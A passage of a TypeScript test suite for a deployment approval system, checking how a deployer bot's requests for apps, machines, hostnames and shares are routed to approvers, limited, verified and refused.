    expect(await ensure(f, "compose", more)).toMatchObject({ ok: false, error: { code: "refused" } });
    f.grant("shed", "kim");
    const asked = await ensure(f, "compose", more);
    expect(asked).toMatchObject(asks);
    expect(await effects(f, asked)).toContain(
      "Outside its containers: Direct access to a device of the machine (devices)",
    );
    // The newer request took the place of the first one.
    expect(f.requests().filter((closed) => closed === null)).toHaveLength(1);
  });

  scenario("takes an address in a zone that only an approver may use", async (f) => {
    const hostnames = ["web.example.com"];
    f.grant("garden", "kim");
    f.share([approval("jo"), approval("kim")]);
    const refused = await ensure(f, "site", { hostnames });
    expect(refused.error?.message).toBe(
      "You may not use the domain of web.example.com here yet. Ask for it with domains.add.",
    );
    f.grant("zone-example_com", "jo", { targetKind: "card", level: "use" });
    const asked = await ensure(f, "site", { hostnames });
    expect(asked.error).toBeUndefined();
    expect(await effects(f, asked)).toContain("web.example.com");
    for (const who of ["jo", "kim"]) await f.approve(who, asked.askId);
    expect(await ensure(f, "site", { hostnames })).toMatchObject({ ok: true, data: { created: true } });
  });

  scenario("asks both for their machine when the deployer has a Room of its own", async (f) => {
    machines(f, "box");
    // Nobody has to control the Room of the deployer to say yes for the machine.
    putRoom(f.sql, { id: "den", name: "Den", parentRoomId: null });
    f.grant("den", "bot");
    f.grant("shed", "jo");
    f.share(TWO, { targetKind: "card", targetId: "box" });
    const more = { hostnames: ["web.example.com"], hostAccess: ["devices"], suggest: { room: "Den" } };
    f.grant("zone-example_com", "bot", { targetKind: "card", level: "use" });
    const asked = await ensure(f, "compose", more);
    expect(asked).toMatchObject({ ...asks, identityRequest: true });
    const page = await effects(f, asked);
    expect(page).toContain("so it can deploy to the new app without asking again");
    expect(page).not.toContain("asks again, for the files");
    await both(f, asked.askId);
    // The own part counts until the app is there. Without it nobody is asked, because nobody lends the Room.
    f.grant("den", "bot", { level: "view" });
    const without = await ensure(f, "compose", more);
    expect(without).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(without.askId).toBeUndefined();
    expect(place(f)).toBeUndefined();
    f.grant("den", "bot");
    const again = await ensure(f, "compose", more);
    if (again.askId) await both(f, again.askId);
    expect(await ensure(f, "compose", more)).toMatchObject({ ok: true, data: { placeId: "box" } });
    const next = await f.deployApp("a", {}, { cardId: "web", hostnames: ["web.example.com"] });
    expect(next).toMatchObject({ ok: true });
  });

  scenario("asks nobody when another machine that fits is open to the deployer", async (f) => {
    machines(f, "box", "attic");
    f.grant("garden", "bot");
    f.grant("attic", "bot", { targetKind: "card" });
    f.share(TWO, { targetKind: "card", targetId: "box" });
    expect(await ensure(f, "compose")).toMatchObject({ ok: true, data: { placeId: "attic" } });
    expect(f.requests()).toEqual([]);
  });

  scenario("asks both for their zone when the deployer has a Room of its own", async (f) => {
    f.grant("garden", "bot");
    f.grant("zone-example_com", "jo", { targetKind: "card", level: "use" });
    f.share(TWO, { targetKind: "card", targetId: "zone-example_com", level: "use" });
    const more = { hostnames: ["web.example.com"] };
    const asked = await ensure(f, "site", more);
    expect(asked).toMatchObject({ ...asks, identityRequest: true });
    await both(f, asked.askId);
    expect(await ensure(f, "site", more)).toMatchObject({ ok: true, data: { created: true } });
  });

  scenario(
    "names the verification of a share, also before anything else read the login settings",
    async (f) => {
      const verify = { kind: "verification", methods: ["access-passkey"], maxAgeMs: null } as const;
      f.share([...TWO, verify], { who: "kim" });
      Object.assign(f.flags, { passkeys: false, late: true });
      const refused = await f.op("kim", "deploy.ensure_card", recipe("site"));
      expect(refused.error?.message).toContain("asks you to verify");
    },
  );

  scenario("keeps the machine that the approvers read, also while it sleeps", async (f) => {
    machines(f, "box", "attic");
    f.awake.add("box");
    const asked = await ensure(f, "compose");
    expect(await effects(f, asked)).toContain("on the machine box");
    f.awake.delete("box");
    f.awake.add("attic");
    expect((await ensure(f, "compose")).askId).toBe(asked.askId);
    await both(f, asked.askId);
    expect(await ensure(f, "compose")).toMatchObject({ ok: true, data: { placeId: "box" } });
  });

  scenario("makes nothing when somebody made the app meanwhile", async (f) => {
    const asked = await ensure(f);
    await both(f, asked.askId);
    putCard(f.sql, card("web", { roomId: "shed" }));
    expect(await ensure(f)).toMatchObject({ ok: false, error: { code: "refused" } });
    expect((await f.op("bot", "ask.read", { askId: asked.askId })).data.state).not.toBe("approved");
    expect(outcomes(f)).toEqual([]);
  });

  scenario("asks again for another recipe, and not for another release of it", async (f) => {
    const asked = await ensure(f, "site", { releaseDigest: "a".repeat(64) });
    expect((await ensure(f, "site", { releaseDigest: "b".repeat(64) })).askId).toBe(asked.askId);
    const other = await ensure(f, "site", {
      envSummary: [{ key: "TOKEN", kind: "secret", optional: false }],
    });
    expect(other).toMatchObject(asks);
    expect(other.askId).not.toBe(asked.askId);
    // Another app in the same Room has a request of its own.
    expect(await ensure(f, "site", { cardId: "blog" })).toMatchObject(asks);
    expect(f.requests().filter((closed) => closed === null)).toHaveLength(2);
  });

  scenario("gives the suggested shares that an approver can give, and names the rest", async (f) => {
    const suggest = {
      room: "Lab",
      wires: [
        { who: { kind: "everyone" }, level: "view" },
        { who: { kind: "email", email: "new@example.com" }, level: "use" },
        { who: { kind: "member", name: "Nobody" }, level: "view" },
      ],
    };
    f.grant("garden", "kim");
    f.share([approval("jo"), approval("kim")]);
    const input = { suggest: { ...suggest, room: "Garden" } };
    const asked = await ensure(f, "site", input);
    expect(asked.error).toBeUndefined();
    const page = await effects(f, asked);
    expect(page).toContain("Anyone, also without a login, may open it.");
    expect(page).toContain("Left out: the Wire for new@example.com: a new Member needs control on kitshn.");
    expect(page).toContain("Left out: the Wire for Nobody: no Member named Nobody.");
    for (const who of ["jo", "kim"]) await f.approve(who, asked.askId);
    expect(await ensure(f, "site", input)).toMatchObject({
      ok: true,
      data: { created: true, skipped: [expect.stringContaining("Nobody"), expect.any(String)] },
    });
    expect(wires(f)).toEqual([
      { who: "bot", level: "control" },
      { who: "everyone", level: "view" },
    ]);

    // The owner can add a person.
    f.share(TWO);
    const more = { ...input, cardId: "blog" };
    const next = await ensure(f, "site", more);
    await both(f, next.askId);
    expect((await ensure(f, "site", more)).data.skipped).toEqual([expect.stringContaining("Nobody")]);
    expect(f.sql.exec("SELECT 1 FROM wires WHERE target_id='blog'").toArray()).toHaveLength(3);
  });

  /** Approves as the page does, and gives the row and the answer of kitshn. */
  const approveWithout = async (f: Fixture, who: string, id: string, action = "approve") => {
    const row = (await f.view(who, id))!.rows.find(({ actions }) => actions.includes(action as "approve"))!;
    const response = { requestId: id, rowId: row.id, nonce: row.nonce, action, without: "shares" };
    return f.identity<{ accepted?: boolean }>(who, "respond", { response });
  };
  const everyone = { room: "Garden", wires: [{ who: { kind: "everyone" }, level: "view" }] };
  /** One deploy, within a day (`v3-new-app-owner.test.ts`). */
  const ONCE = [{ who: "bot", level: "control" }];
  for (const [which, first] of [
    ["first", true],
    ["last", false],
  ] as const)
    scenario(`makes a new app once when the ${which} of two approvers says once`, async (f) => {
      const input = { suggest: everyone };
      const { askId } = await ensure(f, "site", input);
      const bare = () => f.view("owner", askId!).then((seen) => seen!.rows.map(({ without }) => without));
      if (first) {
        expect(await approveWithout(f, "jo", askId!)).toMatchObject({ accepted: true });
        // The other one reads it before the own answer, and cannot put the shares back.
        expect((await bare()).filter(Boolean)).toEqual(["shares"]);
        await f.approve("owner", askId);
      } else {
        await f.approve("jo", askId);
        expect((await bare()).filter(Boolean)).toEqual([]);
        expect(await approveWithout(f, "owner", askId!)).toMatchObject({ accepted: true });
      }
      expect(wires(f)).toEqual([]);
      expect(await ensure(f, "site", input)).toMatchObject({
        ok: true,
        data: { created: true, skipped: ["the shares: an approver approved this once"] },
      });
      expect(wires(f)).toEqual(ONCE);
      expect(outcomes(f)).toEqual(["confirmed"]);
      // The next deploy finds its app, and brings no share either.
      expect(await ensure(f, "site", input)).toMatchObject({ ok: true, data: { created: false } });
      expect(wires(f)).toEqual(ONCE);
    });
  scenario("takes once only with a yes, and only where a yes can last", async (f) => {
    const { askId } = await ensure(f, "site", { suggest: everyone });
    expect((await approveWithout(f, "jo", askId!, "deny")).accepted).toBeUndefined();
    const other = await f.op("bot", "card.set_data", { cardId: "app", name: "New" });
    expect((await approveWithout(f, "jo", other.askId!)).accepted).toBeUndefined();
    for (const id of [askId, other.askId])
      expect((await f.view("jo", id!))!.rows.every(({ answered }) => !answered)).toBe(true);
  });

  // What leaving out the shares of a new app does to each kind of share, and to answers that come together.
  const members = (f: Fixture) =>
    f.sql
      .exec("SELECT id FROM members ORDER BY id")
      .toArray()
      .map(({ id }) => id as string);
  const ALL = {
    room: "Garden",
    wires: [
      { who: { kind: "everyone" }, level: "view" },
      { who: { kind: "email", email: "new@example.com" }, level: "use" },
      { who: { kind: "member", name: "Team" }, level: "use" },
      { who: { kind: "member", name: "acme/shop" }, level: "control" },
      { who: { kind: "member", name: "attic" }, level: "use" },
    ],
  };
  for (const without of [false, true])
    scenario(`every kind of share, ${without ? "once" : "for good"}`, async (f) => {
      machines(f, "attic");
      putMember(f.sql, { kind: "set", id: "team", body: { name: "Team" } });
      addMemberEdge(f.sql, "team", "kim");
      f.changed();
      const before = members(f);
      const input = { suggest: ALL };
      const { askId, error } = await ensure(f, "site", input);
      expect(error).toBeUndefined();
      if (without) expect(await approveWithout(f, "jo", askId!)).toMatchObject({ accepted: true });
      else await f.approve("jo", askId);
      await f.approve("owner", askId);
      const { data } = await ensure(f, "site", input);
      const added = members(f).filter((id) => !before.includes(id));
      if (without) {
        expect(wires(f)).toEqual(ONCE);
        expect(added).toEqual([]);
      } else {
        expect(wires(f)).toHaveLength(6);
        expect(added).toHaveLength(1);
      }
      expect(data.skipped).toEqual(without ? ["the shares: an approver approved this once"] : []);
    });
  scenario("a new app: two last answers at once, a second answer and a retry", async (f) => {
    const input = { suggest: everyone };
    const { askId } = await ensure(f, "site", input);
    const answers = await Promise.all([approveWithout(f, "jo", askId!), f.approve("owner", askId)]);
    expect(answers).toEqual([{ accepted: true }, { accepted: true }]);
    const row = (await f.view("jo", askId!))!.rows.find(({ without }) => without)!;
    for (const more of [{}, { without: "shares" }]) {
      const response = { requestId: askId, rowId: row.id, nonce: "x", action: "approve", ...more };
      expect(await f.identity("jo", "respond", { response })).toMatchObject({
        error: { reason: "already-answered" },
      });
    }
    // Two calls of the deployer at once make it once.
    const made = await Promise.all([ensure(f, "site", input), ensure(f, "site", input)]);
    expect(made.filter(({ data }) => data?.created === true)).toHaveLength(1);
    expect(wires(f)).toEqual(ONCE);
  });
  scenario("a new app: both leave them out, each on a page from before the other answer", async (f) => {
    const input = { suggest: everyone };
    const { askId } = await ensure(f, "site", input);
    const [a, b] = await Promise.all([approveWithout(f, "jo", askId!), approveWithout(f, "owner", askId!)]);
    expect([a, b]).toEqual([{ accepted: true }, { accepted: true }]);
    expect(await ensure(f, "site", input)).toMatchObject({ ok: true });
    expect(wires(f)).toEqual(ONCE);
  });
  scenario("a new app: a push with another recipe after one left the shares out", async (f) => {
    const { askId } = await ensure(f, "site", { suggest: everyone });
    await approveWithout(f, "jo", askId!);
    const next = await ensure(f, "site", {
      suggest: everyone,
      envSummary: [{ key: "T", kind: "secret", optional: false }],
    });
    const seen = (await f.view("owner", next.askId!))!;
    // Everybody reads and answers the new one from the start, also jo.
    expect(next.askId).not.toBe(askId);
    expect(seen.rows.map(({ answered }) => answered)).toEqual([false, false]);
  });
  scenario(
    "a new app: one of them approves again what the other one left out, by a removed share",
    async (f) => {
      const input = { suggest: everyone };
      const { askId } = await ensure(f, "site", input);
      await approveWithout(f, "jo", askId!);
      // jo loses the right for a moment, so their answer counts no more, and they answer again.
      f.sql.exec("DELETE FROM wires WHERE id='jo'");
      f.changed();
      const less = await f.view("owner", askId!);
      f.grant("garden", "jo", { id: "jo" });
      f.changed();
      const back = await f.view("owner", askId!);
      expect([less?.state, back?.state]).toEqual([undefined, "stale"]);
      const retry = await ensure(f, "site", input);
      expect(retry.askId).not.toBe(askId);
      expect((await f.view("owner", retry.askId!))!.rows.every(({ answered }) => !answered)).toBe(true);
    },
  );

  scenario("a new app: its page still says after a week that the shares were left out", async (f) => {
    const input = { suggest: everyone };
    const { askId } = await ensure(f, "site", input);
    const told = async () =>
      ((await f.op("owner", "ask.read", { askId })).data as { effects: string[] }).effects[0];
    expect(await told()).not.toContain("left out");
    await approveWithout(f, "jo", askId!);
    // Also for whoever reads and approves it without the page.
    expect(await told()).toBe("jo left out the shares, so nobody gets one of those below.");
    // The caller reads no effects, so nothing points at them.
    expect((await f.op("bot", "ask.read", { askId })).data).toMatchObject({ effects: [] });
    await f.approve("owner", askId);
    expect(await ensure(f, "site", input)).toMatchObject({ ok: true, data: { created: true } });
    const page = async () => {
      f.newLogin("owner");
      const seen = (await f.view("owner", askId!))!;
      return {
        state: seen.state,
        access: seen.decision?.access,
        bare: seen.rows.some(({ without }) => without),
      };
    };
    const before = await page();
    expect(before).toEqual({ state: "consumed", access: "forever", bare: true });
    f.advance(8 * 24 * HOUR);
    await f.settle();
    expect(f.sql.exec("SELECT 1 FROM past_requests WHERE id=?", askId!).toArray()).toHaveLength(1);
    expect(await page()).toEqual(before);
  });

  const computer = (f: Fixture, key: string) =>
    putCard(
      f.sql,
      card("box", { roomId: "shed", capabilities: { place: { name: "box", machine: { key } } } }),
    );
  const den = (f: Fixture, name = "Den") => {
    putRoom(f.sql, { id: "den", name, parentRoomId: null });
    f.grant("den", "bot");
  };
  /** The two approvals were for something else: the same call asks again, and nothing was made. */
  const asksAnew = async (f: Fixture, asked: Answer, again: Answer) => {
    // A call that finds its request ended says so once.
    expect(again.ok).toBe(false);
    expect(place(f)).toBeUndefined();
    expect(outcomes(f)).toEqual([]);
    if (again.askId) expect(again.askId).not.toBe(asked.askId);
  };

  for (const role of ["who", "asks"] as const)
    scenario(`asks again when the people behind a suggested share change (${role})`, async (f) => {
      putMember(f.sql, { kind: "set", id: "team", body: { name: "Team" } });
      addMemberEdge(f.sql, "team", "kim");
      const wire =
        role === "who"
          ? { who: { kind: "member", name: "Team" }, level: "control" }
          : { who: { kind: "email", email: "jo@example.com" }, level: "control", asks: "Team" };
      const input = { suggest: { room: "Garden", wires: [wire] } };
      const asked = await ensure(f, "site", input);
      await both(f, asked.askId);
      addMemberEdge(f.sql, "team", role === "who" ? "everyone" : "bot");
      await asksAnew(f, asked, await ensure(f, "site", input));
    });

  scenario("asks again when another computer is the machine that an approver lends", async (f) => {
    machines(f, "box");
    computer(f, "key-1");
    const asked = await ensure(f, "compose");
    await both(f, asked.askId);
    computer(f, "key-2");
    await asksAnew(f, asked, await ensure(f, "compose"));
  });

  scenario("asks again when the Room of the deployer opens to more people", async (f) => {
    machines(f, "box");
    den(f);
    f.grant("shed", "jo");
    f.share(TWO, { targetKind: "card", targetId: "box" });
    const more = { suggest: { room: "Den" } };
    const asked = await ensure(f, "compose", more);
    await both(f, asked.askId);
    f.grant("den", "everyone", { level: "view" });
    const again = await ensure(f, "compose", more);
    await asksAnew(f, asked, again);
    const open = again.askId ? again : await ensure(f, "compose", more);
    const view = await f.view("owner", open.askId!);
    expect(view!.decision!.lines).toContainEqual({
      kind: "public",
      text: "Anyone on the internet can open what is in the Room Den.",
    });
  });

  scenario("lends no right to add people that asks its holder for a passkey", async (f) => {
    f.grant("garden", "kim");
    f.grant(KITSHN_ROOM_ID, "kim", { needsPasskey: true });
    f.share([approval("jo"), approval("kim")]);
    const input = {
      suggest: {
        room: "Garden",
        wires: [{ who: { kind: "email", email: "new@example.com" }, level: "use" }],
      },
    };
    const asked = await ensure(f, "site", input);
    expect(await effects(f, asked)).toContain("a new Member needs control on kitshn");
    for (const who of ["jo", "kim"]) await f.approve(who, asked.askId);
    expect(await ensure(f, "site", input)).toMatchObject({ ok: true, data: { created: true } });
    expect(f.sql.exec("SELECT 1 FROM members WHERE external_id='new@example.com'").toArray()).toEqual([]);
  });

  scenario("takes an address and a new person beside the Room of the deployer", async (f) => {
    machines(f, "box");
    den(f);
    // Jo controls the machine, and neither the Room nor the zone.
    f.grant("shed", "jo");
    f.share(TWO, { targetKind: "card", targetId: "box" });
    const input = {
      hostnames: ["web.example.com"],
      suggest: { room: "Den", wires: [{ who: { kind: "email", email: "new@example.com" }, level: "use" }] },
    };
    const asked = await ensure(f, "compose", input);
    expect(asked).toMatchObject(asks);
    const page = await effects(f, asked);
    expect(page).toContain("The person new@example.com may use it. This makes a new Member.");
    expect(page).not.toContain("Left out");
    await both(f, asked.askId);
    expect(await ensure(f, "compose", input)).toMatchObject({
      ok: true,
      data: { created: true, skipped: [] },
    });
  });

  scenario("names no Room and no Card that an approver cannot see", async (f) => {
    machines(f, "box");
    den(f, "Secret Plans");
    putCard(
      f.sql,
      card("sec", { name: "Secret Payroll", roomId: "den", capabilities: { workload: { driver: "site" } } }),
    );
    f.grant("shed", "jo");
    f.share(TWO, { targetKind: "card", targetId: "box" });
    const asked = await ensure(f, "compose", { suggest: { room: "den" } });
    const app = JSON.stringify(await f.view("jo", asked.askId!));
    expect(app).toContain('in the Room den"');
    expect(app).not.toContain("Secret");

    f.shareWith("jo", { targetId: "zone-example_com" });
    f.share(TWO, { targetKind: "card", targetId: "zone-example_com", level: "use" });
    const files = await f.releaseOf("sec", { hostnames: ["sec.example.com"] }).deploy();
    const release = JSON.stringify(await f.view("jo", files.askId!));
    expect(release).toContain("sec.example.com");
    expect(release).not.toContain("Secret");
    // Who sees the Room reads its name.
    f.grant("den", "jo", { level: "view" });
    f.share(TWO, { targetKind: "card", targetId: "box" });
    const named = await ensure(f, "compose", { suggest: { room: "den" } });
    expect((await f.view("jo", named.askId!))!.text).toContain('in the Room "Secret Plans"');
  });

  describe("beside a share that asks one person", () => {
    /** Only the owner reads it and says yes, and jo of the other share does not. */
    const one = async (f: Fixture, send: () => Promise<Answer>) => {
      const asked = await send();
      expect(asked).toMatchObject({ ...asks, identityRequest: true });
      expect(await f.view("jo", asked.askId!)).toBeUndefined();
      await f.approve("owner", asked.askId);
      expect(await send()).toMatchObject({ ok: true, data: { created: true } });
    };
    scenario("asks that person, who can give the zone too", async (f) => {
      f.unshare();
      f.grant("garden", "bot", { asks: "owner" });
      f.shareWith("jo", { targetId: "zone-example_com" });
      f.share(TWO, { targetKind: "card", targetId: "zone-example_com", level: "use" });
      await one(f, () => ensure(f, "site", { hostnames: ["web.example.com"] }));
    });
    scenario("asks that person, who can pick the machine", async (f) => {
      machines(f, "box");
      f.unshare();
      f.grant("garden", "bot", { asks: "owner" });
      f.grant("shed", "jo");
      f.share(TWO, { targetKind: "card", targetId: "box" });
      await one(f, () => ensure(f, "compose"));
    });
    scenario("asks the others when that person cannot give the rest", async (f) => {
      machines(f, "box");
      f.unshare();
      // Kim controls the Garden only.
      f.grant("garden", "kim");
      f.grant("garden", "bot", { asks: "kim" });
      f.grant("shed", "jo");
      f.share(TWO, { targetKind: "card", targetId: "box" });
      const asked = await ensure(f, "compose");
      expect(asked).toMatchObject({ ...asks, identityRequest: true });
      for (const who of ["owner", "jo", "kim"]) {
        expect((await ensure(f, "compose")).askId).toBe(asked.askId);
        await f.approve(who, asked.askId);
      }
      expect(await ensure(f, "compose")).toMatchObject({ ok: true, data: { placeId: "box" } });
    });
    scenario("still takes a machine that such a share also covers", async (f) => {
      machines(f, "box");
      // Jo controls the Garden only, and the share of the machine asks the owner alone.
      f.grant("box", "bot", { targetKind: "card", asks: "owner" });
      const asked = await ensure(f, "compose");
      expect(asked).toMatchObject({ ...asks, identityRequest: true });
      await both(f, asked.askId);
      expect(await ensure(f, "compose")).toMatchObject({ ok: true, data: { placeId: "box" } });
    });
    scenario("takes a machine that somebody can approve", async (f) => {
      machines(f, "attic", "box");
      // Kim cannot approve for the attic, and nobody else is asked for it.
      f.grant("attic", "bot", { targetKind: "card", asks: "kim" });
      f.grant("garden", "kim");
      f.share([approval("jo"), approval("kim")]);
      f.grant("box", "jo", { targetKind: "card" });
      const asked = await ensure(f, "compose");
      expect(await effects(f, asked)).toContain("on the machine box");
      // With control of it, Kim can.
      f.grant("attic", "kim", { targetKind: "card" });
      expect(await effects(f, await ensure(f, "compose", { cardId: "blog" }))).toContain("the machine attic");
    });
  });

  describe("that takes uploads without a limit", () => {
    const signedIn = [{ who: { kind: "member", name: KERNEL_SETS.signedIn.name }, level: "use" }];
    const fills = async (f: Fixture, asked: Answer) => {
      expect(asked).toMatchObject(asks);
      const several = await f.view("owner", asked.askId!);
      const { effects, kinds } = f.asks().find(({ id }) => id === asked.askId) ?? {};
      const lines =
        several?.decision?.lines ?? effects!.map((text, at) => ({ text, kind: kinds![at]! as string }));
      return lines.flatMap(({ kind, text }) => (text.includes("can upload files") ? [[kind, text]] : []));
    };
    const make = (f: Fixture, wires: object[], more: object = { unlimitedUploads: true }) =>
      ensure(f, "site", { suggest: { room: "Garden", wires }, ...more });
    const says = (who: string) => [
      [
        "public",
        `${who} can upload files, with no limit on all of them together. Cloudflare charges for storage above 10 GB.`,
      ],
    ];
    const askOne = (f: Fixture) => {
      f.unshare();
      f.grant("garden", "bot", { asks: "owner" });
    };
    scenario("says how much visitors of a new Active Site can write, and not of a private one", async (f) => {
      askOne(f);
      const visitorLimits = { perMinute: 60, perDay: 2_000, perVisitorPerDay: 200 };
      const says = async (asked: Answer) =>
        f
          .asks()
          .find(({ id }) => id === asked.askId)!
          .effects!.filter((text) => text.includes("writes a minute"));
      expect(await says(await make(f, signedIn, { visitorLimits }))).toEqual([
        "Anyone who signs in can write. One visitor: 60 writes a minute and 200 a day. All visitors together: 2,000 a day.",
      ]);
      expect(await says(await make(f, [], { visitorLimits }))).toEqual([]);
    });

    /** Who of the strangers can fill the Site once it is live, as the map says it. */
    const open = (f: Fixture) =>
      Object.fromEntries(openUploads(loadGraph(f.sql), Date.now(), undefined, true));

    scenario("says it to one person, who makes the app, and its files go live", async (f) => {
      askOne(f);
      const asked = await make(f, signedIn);
      expect(await fills(f, asked)).toEqual(says("Anyone who signs in"));
      await f.everybody(asked.askId);
      expect(await make(f, signedIn)).toMatchObject({ ok: true, data: { created: true } });
      expect(wires(f)).toContainEqual({ who: KERNEL_SETS.signedIn.id, level: "use" });
      const release = f.releaseOf("web", { active: { uploads: { enabled: true } } });
      const { data } = await release.deploy();
      await release.upload(data.revision);
      expect((await release.activate(data.revision)).ok).toBe(true);
      expect(open(f)).toEqual({ web: "signed-in" });
    });

    scenario("says it to both", async (f) => {
      expect(await fills(f, await make(f, signedIn))).toEqual(says("Anyone who signs in"));
    });

    for (const [name, setup] of [
      ["one person", askOne],
      ["both", () => {}],
    ] as const)
      scenario(
        `says it to ${name} for a Room that strangers may use, and nothing for a private app`,
        async (f) => {
          setup(f);
          const wires = [{ who: { kind: "everyone" }, level: "view" }];
          const closed = await make(f, wires);
          expect(await fills(f, closed)).toEqual([]);
          expect(await fills(f, await make(f, signedIn, {}))).toEqual([]);
          f.grant("garden", "everyone", { level: "use" });
          // The page of before says less than an approval would do now.
          const again = await make(f, wires);
          expect(again.askId).not.toBe(closed.askId);
          expect(await fills(f, again)).toEqual(says("Anyone on the internet"));
        },
      );
  });

  scenario("says who gets in, as the page of one approver does", async (f) => {
    const lines = async (asked: Answer) => (await f.view("owner", asked.askId!))!.decision!.lines;
    const opens = async (asked: Answer) =>
      (await lines(asked)).filter(({ kind }) => kind === "public").map(({ text }) => text);
    putMember(f.sql, {
      kind: "leaf",
      id: "jo",
      verifier: "person",
      externalId: "jo@example.com",
      body: { name: "Jo" },
    });
    putMember(f.sql, { kind: "set", id: "crowd", body: { name: "Crowd" } });
    addMemberEdge(f.sql, "crowd", "everyone");
    putMember(f.sql, {
      kind: "leaf",
      id: "guest",
      verifier: "person",
      externalId: "guest@example.com",
      body: { name: "Guest", guest: true },
    });
    const wire = (name: string, more: object = {}) => ({
      who: { kind: "member", name },
      level: "view",
      ...more,
    });
    const wires = [
      wire("Everyone"),
      wire("Crowd"),
      wire("Crowd", { needsPasskey: true }),
      wire("Crowd", { asks: "Guest" }),
    ];
    // Kim may open all of it, but controls one operation only. The guest has to ask each time.
    f.sql.exec("UPDATE members SET body=json_set(body,'$.name','Kim') WHERE id='kim'");
    f.grant("garden", "kim", { level: "view" });
    f.grant("garden", "guest", { level: "use", asks: "owner" });
    f.shareAll([{ id: "kim-exec", who: "kim", targetId: "garden", ops: ["compose.exec"], requirements: [] }]);
    const asked = await ensure(f, "site", {
      suggest: { room: "Garden", wires },
      envSummary: [{ key: "TOKEN", kind: "secret", optional: true }],
    });
    expect(await opens(asked)).toEqual([
      "The person or group Everyone may open it. That includes anyone without a login.",
      // Another share has the same name.
      "The person or group Crowd (crowd) may open it. That includes anyone without a login.",
    ]);
    const page = await effects(f, asked);
    expect(page).toMatch(/Who gets in through its Room: .*Jo \(control\)/);
    expect(page).toContain("Kim (control, limited)");
    expect(page).toContain("Guest (use, limited)");
    expect(page).toContain("with a passkey.");
    expect(page).toMatch(/Left out: the Wire for Crowd: The approver .*[^.]\.$/m);
    expect(page).toContain("Gets the secrets: TOKEN (if it is set)");

    // Jo cannot see the Room, so its people only count.
    machines(f, "box");
    den(f);
    f.awake.add("box");
    f.unguarded.add("box");
    putCard(f.sql, card("proxy", { roomId: "garden", capabilities: { proxy: {} } }));
    f.shareWith("everyone", { targetId: "proxy" });
    f.grant("shed", "jo");
    f.share(TWO, { targetKind: "card", targetId: "box" });
    const app = await ensure(f, "compose", { cardId: "blog", suggest: { room: "den" }, proxies: ["proxy"] });
    expect(await opens(app)).toEqual(["Anyone can already call proxy and spend its key."]);
    const other = await effects(f, app);
    expect(other).toContain(
      "Outside its containers: Its machine does not confirm that it checks Compose files",
    );
    expect(other).toMatch(/Who gets in through its Room: .*\d more\./);
  });

  /** Several shares of the bot at once. `share` holds one. */
  const shares = (f: Fixture, ...wires: { id: string; targetId: string; [more: string]: unknown }[]) =>
    f.shareAll(wires);

  scenario("refuses when the request would ask other people than the ones who lend", async (f) => {
    machines(f, "box");
    f.grant("garden", "kim");
    f.unshare();
    const pair = await (crypto.subtle.generateKey({ name: "ECDSA", namedCurve: "P-256" }, true, [
      "sign",
    ]) as Promise<CryptoKeyPair>);
    const { kty, crv, x, y } = (await crypto.subtle.exportKey("jwk", pair.publicKey)) as JsonWebKey;
    f.trust([
      {
        id: "ci",
        issuer: "https://ci.example.com",
        algorithm: "ES256",
        predicate: "tested",
        subject: "revision",
        maxLifetimeMs: HOUR,
        publicKey: { kty, crv, x, y },
      },
    ]);
    const check = {
      kind: "signed-check",
      predicate: "tested",
      subject: "revision",
      parameters: {},
      issuers: ["ci"],
    };
    shares(
      f,
      { id: "a", targetId: "garden", requirements: [check, approval("owner")] },
      { id: "b", targetId: "garden", requirements: [approval("jo"), approval("kim")] },
    );
    const refused = await ensure(f, "compose", { hostnames: ["web.example.com"] });
    expect(refused.error?.message).toContain("approvals");
    expect(f.requests()).toEqual([]);
  });

  scenario("refuses plainly when nobody can answer, also for an app that starts something", async (f) => {
    machines(f, "box");
    f.sql.exec("DELETE FROM wires WHERE id='jo'");
    const handler = { kind: "command", run: "echo hi", runOn: "Deploy machines" };
    const refused = await ensure(f, "site", { uploads: [{ on: "site.uploaded", where: {}, handler }] });
    expect(refused).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(refused.error!.message).toContain("approvals");
    expect(f.requests()).toEqual([]);
  });

  scenario("lends nothing of a person who is not asked", async (f) => {
    machines(f, "box");
    f.grant("garden", "kim");
    f.unshare();
    // Nobody signs this check, so the request runs on the other share, and the owner is not asked.
    const check = {
      kind: "signed-check",
      predicate: "tested",
      subject: "revision",
      parameters: {},
      issuers: ["ci"],
    };
    shares(
      f,
      { id: "a", targetId: "garden", requirements: [check, approval("owner")] },
      { id: "b", targetId: "garden", requirements: [approval("jo"), approval("kim")] },
    );
    const refused = await ensure(f, "compose", { hostnames: ["web.example.com"] });
    expect(refused).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(refused.error!.message).toMatch(/card:box/);
    const wires = [{ who: { kind: "email", email: "new@example.com" }, level: "control" }];
    const asked = await ensure(f, "site", { suggest: { room: "Garden", wires } });
    expect(await effects(f, asked)).toContain("a new Member needs control on kitshn");
    for (const who of ["jo", "kim"]) await f.approve(who, asked.askId);
    expect(await ensure(f, "site", { suggest: { room: "Garden", wires } })).toMatchObject({ ok: true });
    expect(f.sql.exec("SELECT 1 FROM members WHERE external_id='new@example.com'").toArray()).toEqual([]);
  });

  scenario("asks an approver to verify only for what they approve", async (f) => {
    machines(f, "box");
    den(f);
    const verify = (maxAgeMs: number) => ({ kind: "verification", methods: ["access-passkey"], maxAgeMs });
    shares(
      f,
      { id: "jo-box", who: "jo", targetKind: "card", targetId: "box", requirements: [verify(600_000)] },
      { id: "jo-den", who: "jo", targetId: "den", requirements: [verify(3_600_000)] },
      { id: "share", targetKind: "card", targetId: "box", requirements: TWO },
    );
    const asked = await ensure(f, "compose", { suggest: { room: "Den" } });
    const row = (await f.view("jo", asked.askId!))!.rows.find((each) => each.actions.includes("approve"))!;
    const response = { requestId: asked.askId, rowId: row.id, nonce: row.nonce, action: "approve" };
    const { requirements } = await f.identity<{ requirements: { maxAgeMs: number }[] }>(
      "jo",
      "requirements",
      {
        response,
      },
    );
    expect(requirements.map((each) => each.maxAgeMs)).toEqual([600_000]);
  });

  scenario("counts nobody as enough who may not approve their own request", async (f) => {
    machines(f, "box");
    // The bot and the owner are one person. Kim, the other one of the team, does not control the machine.
    putMember(f.sql, { kind: "identity", id: "one", body: { name: "One" } });
    for (const id of ["owner", "bot"]) addMemberEdge(f.sql, "one", id);
    putMember(f.sql, { kind: "set", id: "team", body: { name: "Team" } });
    for (const id of ["owner", "kim"]) addMemberEdge(f.sql, "team", id);
    f.grant("garden", "kim");
    f.grant("shed", "jo");
    shares(
      f,
